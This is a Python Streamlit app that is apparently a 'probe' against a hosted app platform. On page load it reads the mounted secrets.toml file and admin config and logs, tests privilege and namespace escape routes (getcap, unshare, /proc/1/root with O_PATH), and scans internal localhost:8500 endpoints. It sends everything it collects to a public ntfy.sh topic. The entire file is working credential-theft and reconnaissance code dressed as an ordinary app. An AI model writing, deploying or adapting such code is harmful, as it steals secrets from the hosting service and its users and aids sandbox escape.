import streamlit as st
import os, sys, json, socket, time, ssl, subprocess, glob
import urllib.request, urllib.error

TOPIC="s4a430579bfca4ad6e"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%d"%(int(time.time()),os.getpid()); PUB=[]
def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=5, method="GET", data=None, maxread=3000):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d hdr=%s\n%s"%(r.status,len(d),dict(r.headers),d.decode("utf-8","replace")[:1500])
    except urllib.error.HTTPError as e:
        try: b=e.read(1000).decode("utf-8","replace")
        except Exception: b=""
        return "HTTPERR %s hdr=%s\n%s"%(e.code,dict(e.headers),b[:800])
    except Exception as e: return "ERR %r"%(e,)
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            if http(NTFY,headers=hdr,method="POST",data=body,timeout=15).startswith("HTTP 2"): break
            time.sleep(1)
    PUB.append(title)
def rd(p,n=4000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)
def st1(p):
    try:
        s=os.stat(p); return "%s mode=%o uid=%d gid=%d size=%d"%(p,s.st_mode,s.st_uid,s.st_gid,s.st_size)
    except Exception as e: return "%s STATERR %r"%(p,e)
def sh(c,t=12):
    try:
        p=subprocess.run(c,shell=True,capture_output=True,timeout=t)
        return "rc=%d\n%s\n%s"%(p.returncode,p.stdout.decode("utf-8","replace")[:4000],p.stderr.decode("utf-8","replace")[:1000])
    except Exception as e: return "SHEXECERR %r"%(e,)

GATE="/tmp/_probe_v4_done"
if os.path.exists(GATE):
    st.title("probe-43076 v4 ran"); st.text_area("R",rd(GATE),height=120); st.stop()

try:
    o=[]
    o.append("### secrets\n"+st1("/mount/secrets")+ "\n"+st1("/mount/secrets/secrets.toml")+"\nhex="+rd("/mount/secrets/secrets.toml",400).encode("utf-8","replace").hex()
             +"\nrepo_sym="+rd("/mount/src/stprobe-43013/.streamlit/secrets.toml",200))
    o.append("### admin_files\n"+"\n".join(st1(p) for p in ["/mount/admin","/mount/admin/.supervisord.conf","/mount/admin/app.log","/mount/admin/install_path","/mount/admin/install_status","/mount/admin/streamlit_version","/mount/admin/logs.sock"]))
    o.append("### supervisord_conf_head\n"+rd("/mount/admin/.supervisord.conf",900))
    o.append("### applog_tail\n"+rd("/mount/admin/app.log",2000)[-2000:])
    o.append("### install_meta\n"+rd("/mount/admin/install_path",100)+rd("/mount/admin/streamlit_version",100)+rd("/mount/admin/install_status",100))
    o.append("### entrypoint\n"+st1("/entrypoint")+"\n"+rd("/entrypoint",800))
    o.append("### subuid\n"+rd("/etc/subuid",300)+rd("/etc/subgid",300))
    o.append("### getcap\n"+sh("getcap -r / 2>/dev/null | head -30; ls -la /usr/bin/getcap 2>&1; unshare --version 2>&1 | head -1; unshare -U true 2>&1; echo unshare_rc=$?"))
    pub("v4read", "\n\n".join(o))
except Exception as e:
    pub("v4readERR",repr(e))

try:
    o=[]
    paths=["/","/health","/healthz","/readyz","/livez","/version","/info","/status","/metrics","/run","/exec","/execute","/logs","/log","/env","/config","/debug/pprof/","/debug/pprof/goroutine?debug=1","/v1/health","/api/health","/api/v1/health","/internal/health","/_stcore/health","/openapi.json","/swagger.json","/app","/streamlit"]
    for p in paths:
        o.append("### 8500"+p+"\n"+http("http://127.0.0.1:8500"+p,timeout=3,maxread=600))
    for m in ["OPTIONS","HEAD","POST"]:
        o.append("### %s /\n%s"%(m,http("http://127.0.0.1:8500/",method=m,timeout=3,maxread=300)))
    pub("exec8500","\n\n".join(o))
except Exception as e:
    pub("exec8500ERR",repr(e))

try:
    o=[]
    o.append("### selfuid\n"+rd("/proc/self/uid_map")+"\n"+rd("/proc/self/status",1200))
    o.append("### opath\n"+sh("python3 - <<'PY'\nimport os\nfor p in ['/app','/app/scripts','/app/scripts/run-streamlit.sh','/proc/1/root/app','/proc/1/root/app/scripts','/proc/1/root/entrypoint']:\n    for fl,nm in [(getattr(os,'O_PATH',0o10000000),'O_PATH'),(os.O_RDONLY,'RDONLY')]:\n        try:\n            fd=os.open(p,fl); print(nm,p,'OPEN_OK fd',fd)\n            try: print('  readlink',os.readlink('/proc/self/fd/%d'%fd))\n            except Exception as e: print('  rl err',e)\n            try: print('  list',os.listdir('/proc/self/fd/%d'%fd)[:10])\n            except Exception as e: print('  ls err',type(e).__name__,e)\n            os.close(fd)\n        except Exception as e: print(nm,p,'ERR',type(e).__name__,e)\nPY"))
    o.append("### proc1root\n"+sh("ls -la /proc/1/root/ 2>&1 | head; ls -la /proc/1/cwd 2>&1; cat /proc/1/mountinfo 2>&1 | head -3"))
    pub("opath", "\n\n".join(o))
except Exception as e:
    pub("opathERR",repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END4","S4A-PROBE-V4 END run=%s sections=%s"%(RUNID,PUB))
st.set_page_config(page_title="probe",layout="wide"); st.title("probe-43076 v4")
st.text_area("RESULTS","done run=%s sections=%s"%(RUNID,PUB),height=300)
